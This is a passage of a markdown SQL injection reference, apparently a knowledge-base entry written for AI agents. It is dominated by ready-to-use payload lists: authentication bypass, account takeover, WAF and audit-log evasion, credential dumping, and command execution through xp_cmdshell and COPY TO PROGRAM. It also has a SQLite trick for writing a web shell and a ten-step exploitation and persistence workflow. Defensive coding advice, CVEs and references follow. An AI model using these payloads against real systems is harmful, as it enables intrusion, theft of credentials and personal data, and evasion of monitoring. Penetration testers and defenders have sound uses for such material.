admin' AND 1=1--                       -- Second-order: boolean-blind via stored username
attacker@evil.com"),("admin@target.com","known_hash") ON DUPLICATE KEY UPDATE password="known_hash"--  -- MySQL: ATO via ON DUPLICATE KEY
test@x.com', comment_id=1234 ON DUPLICATE KEY UPDATE comments='injected'/*  -- ON DUPLICATE KEY: PK hijack
'+(SELECT conv(hex(substr(table_name,1,6)),16,10) FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1)+'  -- INSERT: numeric exfil via conv()
bond'|conv(hex(substr(user(),1,8)),16,10)  -- INSERT/UPDATE: bitwise OR exfil
osanda'|conv(hex(substr((SELECT password FROM (SELECT * FROM users) x LIMIT 0,1),1,8)),16,10) WHERE id='16'  -- UPDATE: derived table bypass
admin' AND 1=0 UNION ALL SELECT 'admin','81dc9bdb52d04dc20036dbd8313ed055'--  -- Inject MD5 hash of "1234" to bypass hashed password
REF'; UPDATE users SET is_admin=1 WHERE username='attacker'; --  -- Second-order: referral code fires in admin panel
TEST'),('hax','pass',(SELECT flag FROM flags LIMIT 1))-- -   -- Multi-row INSERT exfiltration
0'|conv(hex(substr((SELECT table_name FROM information_schema.tables WHERE table_schema=schema() LIMIT 0,1),1,8)),16,10)  -- INSERT: strict mode compatible
'||(SELECT version())||'               -- Subquery in INSERT reflected field (version disclosure)
```

### WAF Evasion (25 payloads)

```sql
'%09OR%091=1--                         -- Tab character as whitespace
'%0aOR%0a1=1--                         -- Newline as whitespace
'%0bOR%0b1=1--                         -- Vertical tab as whitespace
'%a0OR%a01=1--                         -- Non-breaking space (MySQL)
'/**/OR/**/1=1--                       -- Inline comment as whitespace
'OR(1=1)--                             -- Parentheses eliminate spaces entirely
(1)OR(1)=(1)--                         -- Full parenthesization
admin'/**/OR/**/1=1--                  -- Comment-whitespace for keyword split
/*!50000OR*/1=1--                      -- MySQL versioned comment: runs on >=5.0
' /*!50000OR*/'1'='1'--                -- Versioned comment with string tautology
UNunionION SEselectLECT 1,2,3--       -- Keyword doubling defeats single-strip WAF
' oR 1=1--                             -- Mixed case bypasses case-sensitive WAF
' Or '1'='1'--                         -- Another case variant
%27%20OR%201%3D1--                     -- Single URL-encoded
%2527%2520OR%25201%253D1--             -- Double URL-encoded
' OR 1 LIKE 1--                        -- LIKE replaces filtered =
' OR 1 BETWEEN 0 AND 2--              -- BETWEEN replaces =
' OR 1 REGEXP 1--                      -- REGEXP replaces = (MySQL)
' || 1=1--                             -- Pipe operator replaces OR
' && 1=1--                             -- Ampersand replaces AND (MySQL)
1e0OR'1'='1'--                         -- Scientific notation confuses libinjection
%23%0aOR%201=1%23                      -- Hash comment + newline + OR (MySQL)
' OR JSON_EXTRACT('{"a":1}','$.a')=1-- -- JSON operator bypass (pre-2023 WAFs)
' OR '{"b":2}'::jsonb <@ '{"a":1,"b":2}'::jsonb--  -- PostgreSQL JSON containment
' AND 1=1--sp_password                 -- MSSQL: sp_password suppresses audit logging
```

### DB-Specific (15 payloads)

```sql
-- MySQL
' OR 1=1-- -                           -- MySQL: dash-space-dash comment safety
' OR 1=1 /*!50000AND*/ 1=1--          -- MySQL: versioned comment AND
admin'/*!50000OR*/'1'='1'#             -- MySQL: versioned comment + hash
'; SET @q='SELECT password FROM users'; PREPARE s FROM @q; EXECUTE s;--  -- MySQL: prepared statement injection
0x61646D696E                           -- MySQL: hex literal for 'admin' (no quotes needed)
-- PostgreSQL
' OR true--                            -- PostgreSQL: boolean literal true
' OR $$x$$=$$x$$--                     -- PostgreSQL: dollar-quoting (no single quotes)
'; COPY (SELECT '') TO PROGRAM 'id';-- -- PostgreSQL: command via COPY TO PROGRAM
-- MSSQL
'; EXEC xp_cmdshell 'dir c:\'--       -- MSSQL: directory listing via xp_cmdshell
'; DECLARE @s NVARCHAR(80); SET @s=N'SEL'+N'ECT 1'; EXEC(@s)--  -- MSSQL: string-split keyword
SELECT [password] FROM [users] WHERE [id]=1  -- MSSQL: square bracket identifiers
-- Oracle
' OR 1=1--                             -- Oracle: standard (requires FROM dual in subqueries)
' OR 'x'='x'--                        -- Oracle: string comparison tautology
-- SQLite
' OR 1--                               -- SQLite: boolean shorthand
'; ATTACH DATABASE '/var/www/shell.php' AS pwn; CREATE TABLE pwn.x(y TEXT); INSERT INTO pwn.x VALUES('<?php $_GET["c"]; ?>');--  -- SQLite: write file via ATTACH DATABASE
```

### GBK / Wide-Byte (5 payloads)

```sql
%bf%27 OR 1=1--                        -- 0xBF absorbs backslash escape; quote breaks free
%df%27 OR 1=1--                        -- 0xDF prefix; most common in the wild
%af%27 OR 1=1--                        -- 0xAF prefix
%a8%27 OR 1=1;-- 2                     -- 0xA8 prefix with semicolon terminator
%8C%A8%27 OR 1=1-- 2                   -- Three-byte prefix variant
```

### SQL Truncation (5 payloads)

```sql
admin               1                  -- admin + 15 spaces + 'x' exceeds VARCHAR(20)
admin%20%20%20%20%20%20%20%20%20%20%20%20%20%20%201  -- URL-encoded spaces
victim@example.com                   x -- Email truncation for password reset ATO
admin<U+1F480>after_this_dropped       -- 4-byte emoji triggers utf8mb3 truncation
role_admin_padded_to_overflow_column   -- Role name collision via truncation
```

### Modern Stack -- JSON, GraphQL, ORM (10 payloads)

```sql
-- REST API JSON body
{"username":"admin'--","password":"x"}                    -- Comment truncation in JSON
{"username":"' OR '1'='1'--","password":"x"}              -- Tautology via JSON body
{"username":"' OR 1=1--","password":"x"}                  -- Numeric tautology in JSON
-- GraphQL mutation variables
{"query":"mutation{login(user:\"admin'--\",pass:\"x\"){token}}"}  -- GraphQL auth bypass
{"variables":{"filter":"' OR 1=1--"}}                     -- GraphQL filter injection
-- ORM raw query context (same payloads work when devs use string interpolation)
' OR 1=1--                             -- Works in Sequelize db.query() string template
1; DROP TABLE users--                  -- Stacked query via TypeORM raw query
' OR username LIKE '%admin%'--         -- Django .extra(where=["...%s..."]) injection
-- Header injection (stored in analytics/logging)
User-Agent: ' OR 1=1--                -- Injection via User-Agent (stored in analytics INSERT)
X-Forwarded-For: ' OR '1'='1          -- Injection via IP header (stored in access log table)
```

---

## Exploitation

### 10-Step Exploitation Workflow

**Step 1: Detect injection point.** Submit `'` and `"` to every input vector. Look for SQL errors, page layout changes, or behavioral differences.

**Step 2: Confirm with boolean pairs.** Submit `' AND 1=1--` (true) and `' AND 1=2--` (false). Different responses confirm injection.

**Step 3: Determine context.** Test single quote, double quote, numeric, and parenthesized contexts. Identify which comment syntax works (reveals database type).

**Step 4: Bypass authentication.** For login forms: `admin'--` in the username field. For data filters: `' OR 1=1--` to dump all records.

**Step 5: Enumerate database.** Identify the DBMS using fingerprinting queries. Determine database version, current user, current database name.

```sql
-- MySQL:   SELECT @@version, USER(), DATABASE()
-- PGSQL:   SELECT version(), current_user, current_database()
-- MSSQL:   SELECT @@VERSION, SUSER_SNAME(), DB_NAME()
-- Oracle:  SELECT banner FROM v$version WHERE ROWNUM=1
-- SQLite:  SELECT sqlite_version()
```

**Step 6: Extract schema.** Enumerate tables and columns through the identified database's metadata system.

```sql
-- MySQL/PGSQL/MSSQL: SELECT table_name FROM information_schema.tables
-- Oracle:            SELECT table_name FROM all_tables
-- SQLite:            SELECT name FROM sqlite_master WHERE type='table'
```

**Step 7: Extract sensitive data.** Target user tables, credential stores, configuration tables, API keys, personal data.

**Step 8: Escalate privileges.** Via stacked queries, modify your own account's role/permissions in the database.

```sql
'; UPDATE users SET role='admin' WHERE username='attacker'--
```

**Step 9: Establish persistence.** Create a backdoor account, plant second-order payloads, or write a web shell (SQLite/MSSQL).

**Step 10: Document evidence.** Capture HTTP requests/responses, screenshots, database output. Prepare for responsible disclosure.

---

## Post-Exploitation

### Credential Extraction to Account Takeover

```sql
-- MySQL password hashes
SELECT user, authentication_string FROM mysql.user;
-- PostgreSQL password hashes
SELECT usename, passwd FROM pg_shadow;
-- MSSQL password hashes
SELECT name, password_hash FROM master.sys.sql_logins;
-- Application user credentials
SELECT username, password, email FROM users;
```

Extracted hashes feed into Hashcat/John. Plaintext credentials enable direct account takeover across the application and potentially other services (credential reuse).

### Stacked Queries to Remote Code Execution

**MSSQL -- xp_cmdshell:**

```sql
-- Enable if disabled (requires sysadmin):
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
-- Run:
EXEC xp_cmdshell 'whoami';
```

**PostgreSQL -- COPY TO PROGRAM:**

```sql
COPY (SELECT '') TO PROGRAM 'id > /tmp/pwned';
```

**SQLite -- Web shell via ATTACH DATABASE:**

```sql
ATTACH DATABASE '/var/www/html/shell.php' AS pwn;
CREATE TABLE pwn.x(y TEXT);
INSERT INTO pwn.x VALUES('<?php $_GET["cmd"]; ?>');
```

### Second-Order to Persistent Access

Register multiple accounts with different second-order payloads. These persist in the database and fire whenever the application processes the stored data through an unsafe query path. Password reset flows, admin user management panels, export functions, and background jobs all serve as trigger points.

---

## Detection Evasion

### WAF Bypass Techniques (20+)

**1. Whitespace alternatives:**

| Byte | Hex | Description | DB Support |
|------|-----|-------------|------------|
| Tab | `%09` | Horizontal tab | All |
| Newline | `%0a` | Line feed | All |
| Vertical tab | `%0b` | Vertical tab | MySQL, MSSQL |
| Form feed | `%0c` | Form feed | MySQL, MSSQL |
| Carriage return | `%0d` | CR | All |
| Non-breaking space | `%a0` | NBSP | MySQL |
| Inline comment | `/**/` | Comment as whitespace | All |
| Parentheses | `()` | Grouping eliminates spaces | All |

**2. Case mixing:** `SeLeCt`, `UnIoN`, `oR`, `aNd` -- SQL keywords are case-insensitive but signature-based WAFs may use case-sensitive matching.

**3. Keyword doubling:** `UNunionION SEselectLECT` -- WAF strips inner keyword once, leaving valid outer keyword.

**4. MySQL versioned comments:** `/*!50000UNION*/ /*!50000SELECT*/` -- code inside `/*!NNNNN */` runs only on MySQL >= version NNNNN but WAFs do not parse it.

**5. URL encoding (single/double/triple):** Single: `%27%20OR%201%3D1--`. Double: `%2527%2520OR%25201%253D1--`. Triple: `%252527`.

**6. Hex encoding for strings:** `WHERE username=0x61646D696E` eliminates quotes entirely (MySQL).

**7. CHAR/CHR functions:** `CHAR(97,100,109,105,110)` for MySQL/MSSQL, `CHR(97)||CHR(100)||CHR(105)||CHR(110)` for PostgreSQL/Oracle.

**8. Null byte injection:** `%00' OR 1=1--` -- C-based WAFs stop at null byte; backend processes full string.

**9. JSON-based bypass (Team82, 2022):** JSON operators (`JSON_EXTRACT`, `::jsonb <@`, `->`) bypassed AWS WAF, Cloudflare, Palo Alto, F5, and Imperva.

**10. Content-Type manipulation:** Send JSON body when WAF expects form-encoded, or XML with entity-encoded SQL keywords (`&#x53;ELECT` decodes to `SELECT` after XML parsing).

**11. HTTP Parameter Pollution (HPP):** Split injection across duplicate parameters: `?id=1/*&id=*/OR/*&id=*/1=1--`. Server concatenates; WAF inspects individually.

**12. Chunked Transfer Encoding:** Split HTTP body into chunks so WAF sees incomplete fragments.

**13. Scientific notation:** `1e0OR'1'='1'--` -- confuses libinjection tokenizer.

**14. Operator substitution:** `||` for OR, `&&` for AND, `LIKE` for `=`, `BETWEEN` for `>`, `REGEXP` for `=`.

**15. Backtick/bracket identifiers:** MySQL: `` `union` `select` 1,2,3-- ``. MSSQL: `[union] [select] 1,2,3--`.

**16. Backslash trick (fragmented injection):** Username: `\`. Password: ` OR 1=1#`. The backslash escapes the closing quote, making `' AND pass='` a single string literal, and the OR condition runs.

**17. Overlong payloads:** Exceed WAF inspection buffer (8KB-128KB depending on vendor) with junk data prefix.

**18. WAFFLED multipart/form-data:** Exploit RFC 2231 boundary continuation; WAF parses one boundary, framework parses another.

**19. XML entity encoding:**

```xml
<storeId>&#x31;&#x20;&#x4f;&#x52;&#x20;&#x31;&#x3d;&#x31;</storeId>
<!-- Decodes to: 1 OR 1=1 -->
```

**20. Variable declaration (MSSQL):**

```sql
DECLARE @s NVARCHAR(80); SET @s=N'SEL'+N'ECT 1'; EXEC(@s)
```

### IDS/RASP/SIEM Evasion

- Avoid triggering rate limits by spacing requests (manual or sqlmap `--delay`)
- Use `--tamper=sp_password` on MSSQL to suppress query logging
- Prefer time-based confirmation over error-based (fewer log entries)
- Use legitimate-looking User-Agent strings
- Route through multiple proxy IPs if testing from one source

---

## Variations and Edge Cases

### String vs. Numeric Context

String context (`WHERE name = '$input'`) requires quote breakout (`'`). Numeric context (`WHERE id = $input`) requires no quotes -- inject directly. Test both: `1 AND 1=1` (numeric) and `1' AND '1'='1` (string). If neither triggers, try double-quote: `1" AND "1"="1`.

### Single-Quote vs. Double-Quote vs. Backtick

MySQL accepts both `'string'` and `"string"` (unless `ANSI_QUOTES` is set). PostgreSQL and Oracle use `"` for identifiers only. Test all three: `'`, `"`, `` ` ``.

### Stored Procedure Context

Stored procedures using dynamic SQL (`EXEC(@sql)` in MSSQL, `EXECUTE ... USING` in PostgreSQL) inherit the vulnerability of whatever string concatenation occurs inside them.

### JSON/XML Body Context

Modern APIs pass input as JSON values. Classic payloads work identically inside JSON strings:

```json
{"username": "admin'--", "password": "x"}
```

XML bodies can use entity encoding to hide payloads from WAFs:

```xml
<user>admin&#x27;--</user>
```

### Implicit Type Coercion (MySQL)

MySQL silently converts strings to numbers in numeric context. `'abc' = 0` returns TRUE because the non-numeric string converts to 0. This enables tautologies without traditional OR syntax:

```sql
' OR 'abc'=0--    -- TRUE because string 'abc' converts to integer 0
```

---

## Modern Stack Specifics

### Django (Python)

**Vulnerable patterns:**

```python
# raw() with string formatting -- VULNERABLE
User.objects.raw("SELECT * FROM users WHERE name='%s'" % user_input)

# extra() with string formatting -- VULNERABLE
User.objects.extra(where=["name='%s'" % user_input])
```

**Safe pattern:** Use the ORM's query API with parameterized arguments: `User.objects.filter(name=user_input)`.

**CVE-2024-42005:** SQL injection in Django `QuerySet.values()` and `values_list()` on models with `JSONField`. Crafted JSON key used as an argument enables injection into column aliases.

### Rails (Ruby)

**Vulnerable patterns:**

```ruby
# String interpolation in where -- VULNERABLE
User.where("name = '#{params[:name]}'")

# order() with user input -- VULNERABLE
User.order(params[:sort])
```

**Safe pattern:** `User.where(name: params[:name])` or `User.where("name = ?", params[:name])`.

### Express / Node.js (JavaScript)

**Vulnerable patterns (Sequelize, TypeORM, raw queries):**

```javascript
// String template in raw query -- VULNERABLE
db.query(`SELECT * FROM users WHERE username = '${req.body.username}'`);
```

**Safe pattern:** `db.query('SELECT * FROM users WHERE username = ?', [req.body.username])`.

### Spring (Java)

**Vulnerable patterns:**

```java
// String concatenation -- VULNERABLE
String query = "SELECT * FROM users WHERE name = '" + input + "'";
statement.executeQuery(query);
```

**Safe pattern:** `PreparedStatement` with `?` placeholders.

### Laravel (PHP)

**Vulnerable patterns:**

```php
// Raw DB query with interpolation -- VULNERABLE
DB::select("SELECT * FROM users WHERE name = '$input'");
```

**Safe pattern:** `User::where('name', $input)->get()` or `DB::select('SELECT * FROM users WHERE name = ?', [$input])`.

### Cloud/Serverless Considerations

- AWS Lambda functions connecting to RDS still require parameterized queries
- Serverless frameworks do not add SQL injection protection
- Cloud WAFs (AWS WAF, Cloudflare, Azure WAF) provide a defense layer but are bypassable (Team82, WAFFLED research)
- GraphQL resolvers on Lambda/Cloud Functions are equally vulnerable when building raw SQL

### SPA/API Architecture

Single-page applications communicate exclusively through API calls. Every API endpoint accepting user input and touching a database is a potential injection point. The separation of frontend and backend does not reduce risk -- the backend still concatenates strings if developers use raw queries. Test JSON body parameters, query parameters, path parameters, and headers.

---

## Real-World Examples

### CVEs

| CVE | Software | CVSS | Type | Year |
|-----|----------|------|------|------|
| CVE-2024-43468 | Microsoft SCCM | 9.8 | Unauthenticated stacked queries to RCE | 2024 |
| CVE-2025-1094 | PostgreSQL (psql/libpq) | 8.1 | Client-side quoting bypass via encoding manipulation; stacked queries to RCE | 2025 |
| CVE-2024-45387 | Apache Traffic Control | 9.9 | Authenticated SQLi via crafted PUT request | 2024 |
| CVE-2024-2879 | LayerSlider WordPress | 9.8 | See [Union-Based SQLi](03-Union-Based.md) — UNION extraction demonstrated as max-impact technique | 2024 |
| CVE-2024-1071 | Ultimate Member WordPress | 9.8 | ORDER BY injection in sorting parameter | 2024 |
| CVE-2023-38891 | VTiger CRM | 8.8 | Second-order SQLi in Reports module | 2023 |
| CVE-2023-34362 | MOVEit Transfer | 9.8 | Unauthenticated SQLi; exploited as 0-day by CL0P | 2023 |
| CVE-2024-35182 | Meshery | 9.8 | Stacked queries via ORDER/SORT parameters | 2024 |
| CVE-2024-6632 | Fortra FileCatalyst | 7.2 | SQLi in setup form submission | 2024 |
| CVE-2024-44812 | Online Complaint Site | 9.8 | Classic tautology auth bypass in login form | 2024 |
| CVE-2024-27304 | pgx (Go PostgreSQL driver) | 9.8 | Protocol-level query smuggling via integer overflow (Level 5) | 2024 |

**CVE-2025-1094 detail:** This is a client-side quoting bug in PostgreSQL's `PQescapeLiteral()`, `PQescapeIdentifier()`, `PQescapeString()`, and `PQescapeStringConn()` functions. When `client_encoding=BIG5` and `server_encoding=EUC_TW` or `MULE_INTERNAL`, attackers inject entire SQL statements through psql's backslash handling. Can chain to RCE via psql meta-commands. Discovered by Stephen Fewer (Rapid7) during CVE-2024-12356 research. Initial fix had a regression; re-patched in 17.4/16.8/15.12/14.17/13.20.

**CVE-2024-27304 detail (Level 5 only):** Protocol-level query smuggling in the pgx Go PostgreSQL driver. 32-bit integer overflow in protocol message size tracking allows injection of complete SQL statements at the wire protocol level. This is NOT a syntax-level injection -- it operates below the query parser by corrupting message boundaries between application and database.

### Bug Bounty Writeups

| Program | Technique | Bounty | Source |
|---------|-----------|--------|--------|
| Django (Internet Bug Bounty) | QuerySet.values() JSONField injection (CVE-2024-42005) | $4,263 | [HackerOne #2646493](https://hackerone.com/reports/2646493) |
| U.S. Department of Defense | SQLi in User-Agent header | N/A (VDP) | [HackerOne #2597543](https://hackerone.com/reports/2597543) |
| GSA Bounty (labs.data.gov) | SQLi in User-Agent on csv_to_json endpoint | Disclosed | [HackerOne #297478](https://hackerone.com/reports/297478) |
| Private e-commerce | Classic in-band in search bar | $1,200 | [Medium writeup](https://medium.com/@cybersecprof/how-i-found-a-sql-injection-on-an-e-commerce-platform-step-by-step-bug-bounty-guide-d9fa3a705b9b) |
| Automattic (IntenseDebate) | SQLi in importStatus.php acctid parameter | $350 | [HackerOne #1069561](https://hackerone.com/reports/1069561) |
| Grab (drivegrab.com) | SQLi in Formidable Pro WordPress plugin | Disclosed | [HackerOne #273946](https://hackerone.com/reports/273946) |
| Private program | Double-quote injection rated CVSS 10 | $2,000 | [Medium writeup](https://medium.com/@arrheniuspaelongan09/sql-injection-leads-to-bounty-how-i-found-a-critical-bug-cbacc35a2f19) |
| Acronis | SQLi bypass in agent-manager | Disclosed | [HackerOne #1224660](https://hackerone.com/reports/1224660) |

### Conference Talks

| Talk | Speaker | Conference | Year |
|------|---------|------------|------|
| "SQL Injection Isn't Dead: Smuggling Queries at the Protocol Level" | Paul Gerste (SonarSource) | DEF CON 32 | 2024 |
| "Abusing Microsoft SQL Server with SQLRecon" | Sanjiv Kawa (IBM X-Force Red) | Black Hat Arsenal / DEF CON 31 | 2023 |

### Breaches

**MOVEit Transfer / CL0P (May 2023):**
CVE-2023-34362. Unauthenticated classic SQLi exploited as a 0-day by the CL0P ransomware gang starting May 27, 2023. Used to deploy the LEMURLOOT web shell and exfiltrate massive data volumes. 2,500+ organizations affected globally. Maximus alone had 11.3 million patient records compromised. U.S. Department of Energy and Louisiana OMV breached. CISA advisory AA23-158A.

**ResumeLooters (Nov-Dec 2023):**
A previously unknown group tracked by Group-IB used sqlmap and Acunetix to conduct classic SQL injection attacks against recruitment and retail websites across APAC. 65 websites compromised. 2,188,444 total rows stolen. 510,259 user records including names, phone numbers, dates of birth, and employment history. Stolen data sold on Chinese-speaking Telegram channels.

---

## Skill Progression Path

### Level 0-1: Foundation

1. **Learn SQL basics** -- SELECT, WHERE, AND/OR, INSERT, UPDATE, DELETE, ORDER BY
2. **Understand string literals** -- how quotes delimit data from SQL syntax
3. **Complete PortSwigger labs:**
   - [WHERE clause hidden data retrieval](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data) (APPRENTICE)
   - [Login bypass](https://portswigger.net/web-security/sql-injection/lab-login-bypass) (APPRENTICE)
4. **Practice entry point detection** -- submit `'`, `"`, `;`, `--` to every parameter on a practice target
5. **Learn boolean pair testing** -- `AND 1=1` vs `AND 1=2`
6. **Resources:** PortSwigger Web Security Academy (free), OWASP WebGoat, SQLi-labs

### Level 2-3: Operational

1. **Master sqlmap** -- `--forms`, `--technique`, `--tamper`, `--second-url`, `--level/--risk`
2. **Learn stacked queries** -- understand the MSSQL/PostgreSQL/MySQL support matrix
3. **Practice INSERT/UPDATE/DELETE injection** -- registration and profile edit forms
4. **Study ORDER BY injection** -- conditional CASE WHEN extraction
5. **Explore second-order injection** -- register payloads, trigger via password reset
6. **Build database-specific knowledge** -- comment syntax, string concatenation, type coercion per DBMS
7. **Resources:** HackTheBox, TryHackMe, PentesterLab, real-world CVE reproductions

### Level 4-5: Expert

1. **WAF bypass mastery** -- encoding chains, JSON operators, HPP, scientific notation, WAFFLED techniques
2. **GBK/wide-byte exploitation** -- understand multi-byte encoding mechanics at the byte level
3. **SQL truncation attacks** -- VARCHAR overflow, MySQL strict mode bypass, UTF-8 4-byte truncation
4. **Protocol-level smuggling** -- study DEF CON 32 research, reproduce CVE-2024-27304
5. **ORM injection** -- Sequelize operator injection, Django extra()/raw(), TypeORM raw queries
6. **Polyglot payload development** -- craft payloads that work across multiple contexts and databases
7. **Write custom sqlmap tamper scripts** for specific WAF configurations
8. **Resources:** DEF CON/Black Hat presentations, academic papers (WAFFLED IEEE 2025), CVE reproduction, bug bounty hunting

---

## Defensive Countermeasures

### Primary Defense: Parameterized Queries (Prepared Statements)

Separates SQL structure from data. The query template is a constant string with `?` placeholders. User input binds to placeholders as typed data, never as SQL syntax.

**Java:**

```java
String query = "SELECT * FROM users WHERE username = ? AND password = ?";
PreparedStatement pstmt = connection.prepareStatement(query);
pstmt.setString(1, username);
pstmt.setString(2, password);
ResultSet results = pstmt.executeQuery();
```

**Python (psycopg2):**

```python
cursor.execute(
    "SELECT * FROM users WHERE username = %s AND password = %s",
    (username, password))
```

**PHP (PDO):**

```php
$stmt = $pdo->prepare('SELECT * FROM users WHERE username = ? AND password = ?');
$stmt->execute([$username, $password]);
```

**Node.js (mysql2):**

```javascript
const [rows] = await connection.execute(
  'SELECT * FROM users WHERE username = ? AND password = ?',
  [username, password]
);
```

**C# (.NET):**

```csharp
string query = "SELECT * FROM users WHERE username = @user AND password = @pass";
SqlCommand cmd = new SqlCommand(query, connection);
cmd.Parameters.AddWithValue("@user", username);
cmd.Parameters.AddWithValue("@pass", password);
```

**Limitation:** Parameterized queries protect **values** only. Table names, column names, ORDER BY clauses, and SQL keywords cannot be parameterized. For those, use allow-list validation.

### Secondary Defenses

**Allow-list input validation (for non-parameterizable elements):**

```java
// ORDER BY direction -- map to boolean
String direction = sortAsc ? "ASC" : "DESC";

// Table name -- switch/map to known values
switch(param) {
    case "users": tableName = "users"; break;
    case "orders": tableName = "orders"; break;
    default: throw new ValidationException("Invalid table");
}
```

**Stored procedures** -- safe only if they use parameterized queries internally. Dynamic SQL (`EXEC(@sql)`) inside a stored procedure is still vulnerable.

**Least privilege** -- database accounts should have minimum necessary permissions. Never run web applications as `db_owner`, `DBA`, or `root@%`.

**Error message suppression** -- never display raw SQL errors to users. Log details server-side; show generic error pages to clients.

### What Does NOT Work

| Ineffective Defense | Why It Fails |
|-------------------|--------------|
| `addslashes()` / `magic_quotes` | Bypassed by GBK/wide-byte injection |
| Denylist keyword filtering | Bypassed by encoding, case mixing, comments, operator substitution |
| Character escaping alone | Database-specific, fragile, repeatedly bypassed |
| Stored procedures with dynamic SQL | String concatenation inside procedures is still vulnerable |
| Client-side validation only | Trivially bypassed with Burp/curl |
| WAFs as sole defense | 1,207 bypasses found by WAFFLED research alone |

---

## References

### Standards and Taxonomies

- [CWE-89: Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [CAPEC-66: SQL Injection](https://capec.mitre.org/data/definitions/66.html)
- [OWASP WSTG-INPV-05: Testing for SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)

### Technical References

- [PortSwigger -- SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger -- SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [PortSwigger -- Bypassing Common Filters](https://portswigger.net/support/sql-injection-bypassing-common-filters)
- [Invicti -- SQL Injection Cheat Sheet](https://www.invicti.com/blog/web-security/sql-injection-cheat-sheet)
- [PayloadsAllTheThings -- SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)
- [Tib3rius -- SQLi Cheatsheet](https://tib3rius.com/sqli.html)
- [PentestMonkey -- MySQL SQLi Cheat Sheet](https://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet)
- [PentestMonkey -- MSSQL SQLi Cheat Sheet](https://pentestmonkey.net/cheat-sheet/sql-injection/mssql-sql-injection-cheat-sheet)

### Advanced Research

- [Claroty Team82 -- JSON-Based SQL WAF Bypass (2022)](https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf)
- [WAFFLED: WAF Parsing Discrepancy Exploitation (IEEE 2025)](https://arxiv.org/html/2503.10846v1)
- [DEF CON 32 -- Paul Gerste: SQL Smuggling at the Protocol Level (2024)](https://media.defcon.org/DEF%20CON%2032/DEF%20CON%2032%20presentations/)
- [GoSecure -- Scientific Notation Bug in MySQL / AWS WAF Bypass (2021)](https://gosecure.ai/blog/2021/10/19/a-scientific-notation-bug-in-mysql-left-aws-waf-clients-vulnerable-to-sql-injection/)
- [Spaceraccoon -- Isomorphic SQL Statements](https://spaceraccoon.dev/same-same-but-different-discovering-sql-injections-incrementally-with/)
- [Osanda Malith -- Injection in INSERT, UPDATE, DELETE](https://osandamalith.com/2014/04/26/injection-in-insert-update-and-delete-statements/)
- [Chris Shiflett -- addslashes vs mysql_real_escape_string](https://shiflett.org/blog/2006/addslashes-versus-mysql-real-escape-string)
- [NetSPI -- Second-Order SQLi with DNS Egress](https://www.netspi.com/blog/technical-blog/web-application-pentesting/second-order-sql-injection-with-stored-procedures-dns-based-egress/)

### Breach Reports and Advisories

- [CISA Advisory AA23-158A -- MOVEit Transfer (CVE-2023-34362)](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-158a)
- [Group-IB -- ResumeLooters Campaign](https://www.group-ib.com/blog/resumelooters/)
- [Rapid7 -- CVE-2025-1094 PostgreSQL psql SQL Injection](https://www.rapid7.com/blog/post/2025/02/13/cve-2025-1094-postgresql-psql-sql-injection-fixed/)

### Academic Papers

- "Taxonomy of SQL Injection: ML Trends & Open Challenges" -- IEEE ICSECS 2023 ([IEEE Xplore](https://ieeexplore.ieee.org/document/10256276/))
- "SQL Injection Attack: Detection, Prioritization & Prevention" -- ScienceDirect 2024 ([Link](https://www.sciencedirect.com/science/article/pii/S221421262400173X))

### Labs and Practice

- [PortSwigger Lab: WHERE clause hidden data](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data)
- [PortSwigger Lab: Login bypass](https://portswigger.net/web-security/sql-injection/lab-login-bypass)
- [OWASP WebGoat](https://owasp.org/www-project-webgoat/)
- [HackTheBox](https://www.hackthebox.com/)
- [SQLi-labs](https://github.com/Audi-1/sqli-labs)

---

## AI Agent Metadata

```json
{
  "id": "WEB-CAT01-SQLi-Classic",
  "title": "Classic / In-Band SQL Injection",
  "category": "CAT-01-Injection-Attacks",
  "subcategory": "SQL Injection",
  "cwe": ["CWE-89"],
  "capec": ["CAPEC-66"],
  "owasp": ["A03:2021"],
  "cvss_range": "7.0-10.0",
  "typical_cvss": 9.8,
  "attack_vector": "Network",
  "authentication_required": false,
  "user_interaction": false,
  "impact": {
    "confidentiality": "HIGH",
    "integrity": "HIGH",
    "availability": "HIGH"
  },
  "skill_level": "Low-Medium",
  "detection_difficulty": "Low",
  "prevalence": "High",
  "techniques": [
    "WHERE clause manipulation",
    "Authentication bypass (tautology/comment truncation)",
    "Stacked/piggybacked queries",
    "INSERT/UPDATE/DELETE injection",
    "ORDER BY injection",
    "Second-order (stored) injection",
    "GBK/wide-byte encoding bypass",
    "SQL truncation attack",
    "ON DUPLICATE KEY UPDATE exploitation",
    "Subquery injection",
    "Polyglot payloads",
    "Protocol-level query smuggling"
  ],
  "databases": ["MySQL", "PostgreSQL", "MSSQL", "Oracle", "SQLite"],
  "tools": ["sqlmap", "Burp Suite", "curl", "custom scripts"],
  "related_ids": [
    "WEB-CAT01-SQLi-ErrorBased",
    "WEB-CAT01-SQLi-UnionBased",
    "WEB-CAT01-SQLi-BooleanBlind",
    "WEB-CAT01-SQLi-TimeBased",
    "WEB-CAT01-SQLi-OutOfBand"
  ],
  "references": {
    "cwe": "https://cwe.mitre.org/data/definitions/89.html",
    "capec": "https://capec.mitre.org/data/definitions/66.html",
    "owasp_wstg": "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection",
    "portswigger": "https://portswigger.net/web-security/sql-injection"
  },
  "payload_count": 120,
  "cve_count": 11,
  "writeup_count": 8,
  "last_updated": "2026-03-24",
  "version": "1.0.0"
}
```
